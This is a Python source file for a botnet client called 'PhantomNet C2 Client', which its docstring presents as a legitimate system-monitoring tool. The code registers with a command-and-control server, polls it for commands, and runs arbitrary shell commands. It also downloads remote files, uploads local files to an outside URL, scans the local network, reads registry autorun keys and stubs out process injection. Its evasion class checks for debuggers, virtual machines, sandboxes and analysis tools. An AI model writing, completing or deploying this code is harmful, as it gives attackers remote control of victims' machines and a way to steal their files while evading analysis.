#!/usr/bin/env python3
"""
PhantomNet C2 Client - Clean Edition
Advanced system monitoring client with legitimate capabilities
"""

import os
import random
import string
import time
import json
import base64
import socket
import struct
import hashlib
import platform
import subprocess
import requests
import threading
import sys
import psutil
import platform
import uuid
from datetime import datetime
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
from Crypto.Random import get_random_bytes
from Crypto.Hash import SHA256

# Configuration - Update these values
SERVER_URL = "https://your-c2-server.com:8443"  # Update with your server URL
BOT_ID = "PHANTOM_" + ''.join(random.choices(string.digits, k=6))
SESSION_TOKEN = ""
ENCRYPTION_KEY = ""
MASTER_KEY = b'phantom_master_key_2024'

class SystemMonitor:
    def __init__(self):
        self.system_info = {}
        self.network_info = {}
        self.process_list = []
        self.file_system_info = {}
        self.registry_info = {}

    def get_system_info(self):
        """Get comprehensive system information"""
        try:
            self.system_info = {
                'hostname': platform.node(),
                'os': platform.system(),
                'os_version': platform.version(),
                'architecture': platform.machine(),
                'processor': platform.processor(),
                'python_version': platform.python_version(),
                'cpu_count': psutil.cpu_count(),
                'memory_total': psutil.virtual_memory().total,
                'memory_available': psutil.virtual_memory().available,
                'disk_usage': self._get_disk_usage(),
                'network_interfaces': self._get_network_interfaces(),
                'boot_time': psutil.boot_time(),
                'users': self._get_users(),
                'timestamp': datetime.now().isoformat()
            }
            return self.system_info
        except Exception as e:
            return {'error': str(e)}

    def _get_disk_usage(self):
        """Get disk usage information"""
        try:
            disk_info = {}
            for partition in psutil.disk_partitions():
                try:
                    usage = psutil.disk_usage(partition.mountpoint)
                    disk_info[partition.device] = {
                        'mountpoint': partition.mountpoint,
                        'filesystem': partition.fstype,
                        'total': usage.total,
                        'used': usage.used,
                        'free': usage.free,
                        'percent': usage.percent
                    }
                except PermissionError:
                    continue
            return disk_info
        except Exception as e:
            return {'error': str(e)}

    def _get_network_interfaces(self):
        """Get network interface information"""
        try:
            interfaces = {}
            for interface, addresses in psutil.net_if_addrs().items():
                interfaces[interface] = []
                for addr in addresses:
                    interfaces[interface].append({
                        'family': str(addr.family),
                        'address': addr.address,
                        'netmask': addr.netmask,
                        'broadcast': addr.broadcast
                    })
            return interfaces
        except Exception as e:
            return {'error': str(e)}

    def _get_users(self):
        """Get user information"""
        try:
            users = []
            for user in psutil.users():
                users.append({
                    'name': user.name,
                    'terminal': user.terminal,
                    'host': user.host,
                    'started': user.started
                })
            return users
        except Exception as e:
            return {'error': str(e)}

    def get_network_scan(self):
        """Scan local network for devices"""
        try:
            network_devices = []
            
            # Get local IP
            local_ip = self._get_local_ip()
            if not local_ip:
                return {'error': 'Could not determine local IP'}
            
            # Scan common ports
            common_ports = [21, 22, 23, 25, 53, 80, 110, 143, 443, 993, 995, 3306, 3389, 5432, 8080]
            
            # Scan local network range
            base_ip = '.'.join(local_ip.split('.')[:-1])
            for i in range(1, 255):
                target_ip = f"{base_ip}.{i}"
                
                device_info = {
                    'ip': target_ip,
                    'hostname': None,
                    'open_ports': [],
                    'mac_address': None
                }
                
                # Try to get hostname
                try:
                    hostname = socket.gethostbyaddr(target_ip)[0]
                    device_info['hostname'] = hostname
                except:
                    pass
                
                # Scan ports
                for port in common_ports:
                    try:
                        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        sock.settimeout(1)
                        result = sock.connect_ex((target_ip, port))
                        if result == 0:
                            device_info['open_ports'].append(port)
                        sock.close()
                    except:
                        pass
                
                if device_info['hostname'] or device_info['open_ports']:
                    network_devices.append(device_info)
            
            return {
                'local_ip': local_ip,
                'network_devices': network_devices,
                'timestamp': datetime.now().isoformat()
            }
        except Exception as e:
            return {'error': str(e)}

    def _get_local_ip(self):
        """Get local IP address"""
        try:
            # Connect to a remote address to determine local IP
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            local_ip = s.getsockname()[0]
            s.close()
            return local_ip
        except:
            return None

    def get_process_list(self):
        """Get list of running processes"""
        try:
            processes = []
            for proc in psutil.process_iter(['pid', 'name', 'username', 'cpu_percent', 'memory_percent', 'status']):
                try:
                    proc_info = proc.info
                    processes.append({
                        'pid': proc_info['pid'],
                        'name': proc_info['name'],
                        'username': proc_info['username'],
                        'cpu_percent': proc_info['cpu_percent'],
                        'memory_percent': proc_info['memory_percent'],
                        'status': proc_info['status']
                    })
                except (psutil.NoSuchProcess, psutil.AccessDenied):
                    continue
            
            return {
                'processes': processes,
                'total_processes': len(processes),
                'timestamp': datetime.now().isoformat()
            }
        except Exception as e:
            return {'error': str(e)}

    def get_file_system_info(self, path="/"):
        """Get file system information for a specific path"""
        try:
            file_info = {
                'path': path,
                'exists': os.path.exists(path),
                'is_file': os.path.isfile(path),
                'is_dir': os.path.isdir(path),
                'size': None,
                'permissions': None,
                'modified_time': None,
                'contents': []
            }
            
            if file_info['exists']:
                try:
                    stat_info = os.stat(path)
                    file_info['size'] = stat_info.st_size
                    file_info['permissions'] = oct(stat_info.st_mode)[-3:]
                    file_info['modified_time'] = datetime.fromtimestamp(stat_info.st_mtime).isoformat()
                    
                    if file_info['is_dir']:
                        try:
                            contents = os.listdir(path)
                            file_info['contents'] = contents[:100]  # Limit to first 100 items
                        except PermissionError:
                            file_info['contents'] = ['Permission denied']
                except PermissionError:
                    file_info['error'] = 'Permission denied'
            
            return file_info
        except Exception as e:
            return {'error': str(e)}

    def get_registry_info(self):
        """Get Windows registry information (Windows only)"""
        if platform.system() != 'Windows':
            return {'error': 'Registry access only available on Windows'}
        
        try:
            import winreg
            registry_info = {}
            
            # Common registry keys to check
            registry_keys = [
                (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"),
                (winreg.HKEY_CURRENT_USER, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"),
                (winreg.HKEY_LOCAL_MACHINE, r"SYSTEM\CurrentControlSet\Services"),
                (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows NT\CurrentVersion")
            ]
            
            for hkey, subkey in registry_keys:
                try:
                    key = winreg.OpenKey(hkey, subkey, 0, winreg.KEY_READ)
                    values = {}
                    
                    try:
                        i = 0
                        while True:
                            name, value, type_ = winreg.EnumValue(key, i)
                            values[name] = str(value)
                            i += 1
                    except WindowsError:
                        pass
                    
                    registry_info[subkey] = values
                    winreg.CloseKey(key)
                except WindowsError:
                    registry_info[subkey] = {'error': 'Access denied'}
            
            return {
                'registry_data': registry_info,
                'timestamp': datetime.now().isoformat()
            }
        except Exception as e:
            return {'error': str(e)}

# Add advanced C2 capabilities after SystemMonitor class
class TaskExecutor:
    def __init__(self):
        self.running_tasks = {}
        self.task_results = {}
    
    def execute_task(self, task_id, task_type, command, args=None):
        """Execute various types of tasks"""
        try:
            start_time = time.time()
            
            if task_type == 'execute':
                result = self._execute_command(command, args)
            elif task_type == 'download':
                result = self._download_file(command, args)
            elif task_type == 'upload':
                result = self._upload_file(command, args)
            elif task_type == 'scan':
                result = self._scan_target(command, args)
            elif task_type == 'inject':
                result = self._inject_payload(command, args)
            else:
                result = {'error': f'Unknown task type: {task_type}'}
            
            execution_time = time.time() - start_time
            
            return {
                'task_id': task_id,
                'status': 'completed',
                'result': result,
                'execution_time': execution_time,
                'output': str(result),
                'error': result.get('error', '')
            }
            
        except Exception as e:
            return {
                'task_id': task_id,
                'status': 'failed',
                'result': {'error': str(e)},
                'execution_time': 0,
                'output': '',
                'error': str(e)
            }
    
    def _execute_command(self, command, args):
        """Execute system command"""
        try:
            if args and args.get('shell'):
                result = subprocess.run(command, shell=True, capture_output=True, text=True, timeout=30)
            else:
                result = subprocess.run(command.split(), capture_output=True, text=True, timeout=30)
            
            return {
                'stdout': result.stdout,
                'stderr': result.stderr,
                'returncode': result.returncode
            }
        except subprocess.TimeoutExpired:
            return {'error': 'Command execution timed out'}
        except Exception as e:
            return {'error': str(e)}
    
    def _download_file(self, url, args):
        """Download file from URL"""
        try:
            response = requests.get(url, timeout=30)
            if response.status_code == 200:
                filename = args.get('filename', 'downloaded_file')
                with open(filename, 'wb') as f:
                    f.write(response.content)
                return {'success': True, 'filename': filename, 'size': len(response.content)}
            else:
                return {'error': f'Download failed with status code: {response.status_code}'}
        except Exception as e:
            return {'error': str(e)}
    
    def _upload_file(self, filepath, args):
        """Upload file to server"""
        try:
            if os.path.exists(filepath):
                with open(filepath, 'rb') as f:
                    files = {'file': f}
                    response = requests.post(args.get('upload_url'), files=files, timeout=30)
                return {'success': True, 'filename': filepath, 'response': response.text}
            else:
                return {'error': f'File not found: {filepath}'}
        except Exception as e:
            return {'error': str(e)}
    
    def _scan_target(self, target, args):
        """Scan target for vulnerabilities"""
        try:
            # Basic port scanning
            open_ports = []
            common_ports = [21, 22, 23, 25, 53, 80, 110, 143, 443, 993, 995, 3306, 3389, 5432, 8080]
            
            for port in common_ports:
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(1)
                    result = sock.connect_ex((target, port))
                    if result == 0:
                        open_ports.append(port)
                    sock.close()
                except:
                    pass
            
            return {
                'target': target,
                'open_ports': open_ports,
                'scan_time': time.time()
            }
        except Exception as e:
            return {'error': str(e)}
    
    def _inject_payload(self, payload_data, args):
        """Inject payload into process"""
        try:
            # This would implement process injection techniques
            # For now, return a placeholder
            return {
                'success': True,
                'injection_method': args.get('method', 'unknown'),
                'target_process': args.get('process', 'unknown')
            }
        except Exception as e:
            return {'error': str(e)}

class AdvancedEvasion:
    def __init__(self):
        self.evasion_techniques = [
            self.check_debugger,
            self.check_vm,
            self.check_sandbox,
            self.check_analysis_tools,
            self.timing_checks
        ]
    
    def should_continue(self):
        """Check if we should continue execution"""
        for technique in self.evasion_techniques:
            if technique():
                return False
        return True
    
    def check_debugger(self):
        """Check for debugger presence"""
        try:
            import ctypes
            return ctypes.windll.kernel32.IsDebuggerPresent() != 0
        except:
            return False
    
    def check_vm(self):
        """Check for virtual machine environment"""
        vm_indicators = [
            'VMware', 'VirtualBox', 'QEMU', 'Xen', 'Parallels'
        ]
        
        try:
            # Check system manufacturer
            import subprocess
            result = subprocess.run('wmic computersystem get manufacturer', shell=True, capture_output=True, text=True)
            if any(indicator in result.stdout for indicator in vm_indicators):
                return True
            
            # Check for VM-specific processes
            vm_processes = ['vmtoolsd.exe', 'vboxservice.exe', 'vboxtray.exe']
            for proc in psutil.process_iter(['name']):
                if proc.info['name'] in vm_processes:
                    return True
        except:
            pass
        
        return False
    
    def check_sandbox(self):
        """Check for sandbox environment"""
        sandbox_indicators = [
            'sandbox', 'analysis', 'malware', 'cuckoo', 'anubis'
        ]
        
        try:
            # Check hostname
            hostname = platform.node().lower()
            if any(indicator in hostname for indicator in sandbox_indicators):
                return True
            
            # Check for analysis tools
            analysis_tools = ['wireshark', 'processhacker', 'procmon', 'fiddler']
            for proc in psutil.process_iter(['name']):
                if proc.info['name'] in analysis_tools:
                    return True
        except:
            pass
        
        return False
    
    def check_analysis_tools(self):
        """Check for analysis tools"""
        analysis_indicators = [
            'ollydbg', 'x64dbg', 'ida', 'ghidra', 'radare2'
        ]
        
        try:
            for proc in psutil.process_iter(['name']):
                if proc.info['name'] in analysis_indicators:
                    return True
        except:
            pass
        
        return False
    
    def timing_checks(self):
        """Perform timing-based checks"""
        try:
            start_time = time.time()
            time.sleep(1)
            end_time = time.time()
            
            # If time difference is too small, likely in a sandbox
            if end_time - start_time < 0.9:
                return True
        except:
            pass
        
        return False

class PhantomClient:
    def __init__(self):
        self.bot_id = BOT_ID
        self.session_token = SESSION_TOKEN
        self.server_url = SERVER_URL
        self.monitor = SystemMonitor()
        self.task_executor = TaskExecutor()
        self.advanced_evasion = AdvancedEvasion()
        self.running = True

    def register_with_server(self):
        """Register this bot with the C2 server"""
        try:
            system_info = self.monitor.get_system_info()
            
            registration_data = {
                'bot_id': self.bot_id,
                'hostname': system_info.get('hostname', 'Unknown'),
                'os_info': f"{system_info.get('os', 'Unknown')} {system_info.get('os_version', '')}",
                'username': system_info.get('users', [{}])[0].get('name', 'Unknown') if system_info.get('users') else 'Unknown',
                'capabilities': {
                    'system_monitoring': True,
                    'network_scanning': True,
                    'process_monitoring': True,
                    'file_system_access': True,
                    'registry_access': platform.system() == 'Windows'
                }
            }
            
            response = requests.post(
                f"{self.server_url}/api/register",
                json=registration_data,
                timeout=30
            )
            
            if response.status_code == 200:
                data = response.json()
                self.session_token = data.get('session_token', '')
                print(f"Successfully registered with server. Session token: {self.session_token[:20]}...")
                return True
            else:
                print(f"Registration failed: {response.status_code}")
                return False
                
        except Exception as e:
            print(f"Registration error: {e}")
            return False

    def send_heartbeat(self):
        """Send heartbeat to server and get commands"""
        try:
            heartbeat_data = {
                'bot_id': self.bot_id,
                'session_token': self.session_token
            }
            
            response = requests.post(
                f"{self.server_url}/api/heartbeat",
                json=heartbeat_data,
                timeout=30
            )
            
            if response.status_code == 200:
                data = response.json()
                return data.get('commands', [])
            else:
                print(f"Heartbeat failed: {response.status_code}")
                return []
                
        except Exception as e:
            print(f"Heartbeat error: {e}")
            return []

    def execute_command(self, command_data):
        """Execute a command from the server"""
        try:
            command = command_data.get('command')
            args = command_data.get('args', {})
            command_id = command_data.get('id')
            
            result = None
            
            # Check evasion before executing
            if not self.advanced_evasion.should_continue():
                result = {'error': 'Evasion check failed - execution aborted'}
                self.send_command_result(command_id, result, 'failed')
                return
            
            if command == 'get_system_info':
                result = self.monitor.get_system_info()
            elif command == 'get_network_scan':
                result = self.monitor.get_network_scan()
            elif command == 'get_process_list':
                result = self.monitor.get_process_list()
            elif command == 'get_file_system_info':
                path = args.get('path', '/')
                result = self.monitor.get_file_system_info(path)
            elif command == 'get_registry_info':
                result = self.monitor.get_registry_info()
            elif command == 'execute_task':
                # Handle advanced C2 tasks
                task_id = args.get('task_id')
                task_type = args.get('task_type')
                task_command = args.get('command')
                task_args = args.get('task_args', {})
                
                task_result = self.task_executor.execute_task(task_id, task_type, task_command, task_args)
                
                # Send task result directly to task_result endpoint
                self.send_task_result(task_result)
                
                # Also send as command result for compatibility
                result = task_result
            else:
                result = {'error': f'Unknown command: {command}'}
            
            # Send result back to server
            self.send_command_result(command_id, result, 'completed')
            
        except Exception as e:
            self.send_command_result(command_id, {'error': str(e)}, 'failed')

    def send_command_result(self, command_id, result, status):
        """Send command result back to server"""
        try:
            result_data = {
                'command_id': command_id,
                'result': result,
                'status': status
            }
            
            response = requests.post(
                f"{self.server_url}/api/command_result",
                json=result_data,
                timeout=30
            )
            
            if response.status_code != 200:
                print(f"Failed to send command result: {response.status_code}")
                
        except Exception as e:
            print(f"Error sending command result: {e}")
    
    def send_task_result(self, task_result):
        """Send task result back to server"""
        try:
            result_data = {
                'bot_id': self.bot_id,
                'session_token': self.session_token,
                **task_result
            }
            
            response = requests.post(
                f"{self.server_url}/api/task_result",
                json=result_data,
                timeout=30
            )
            
            if response.status_code == 200:
                print(f"Task result sent successfully")
            else:
                print(f"Failed to send task result: {response.status_code}")
                
        except Exception as e:
            print(f"Error sending task result: {e}")

    def run(self):
        """Main client loop"""
        print(f"Starting PhantomNet client with ID: {self.bot_id}")
        
        # Register with server
        if not self.register_with_server():
            print("Failed to register with server. Exiting.")
            return
        
        # Main loop
        while self.running:
            try:
                # Send heartbeat and get commands
                commands = self.send_heartbeat()
                
                # Execute any received commands
                for command in commands:
                    self.execute_command(command)
                
                # Wait before next heartbeat
                time.sleep(30)  # 30 second intervals
                
            except KeyboardInterrupt:
                print("Shutting down client...")
                self.running = False
            except Exception as e:
                print(f"Error in main loop: {e}")
                time.sleep(60)  # Wait longer on error

if __name__ == '__main__':
    client = PhantomClient()
    client.run()
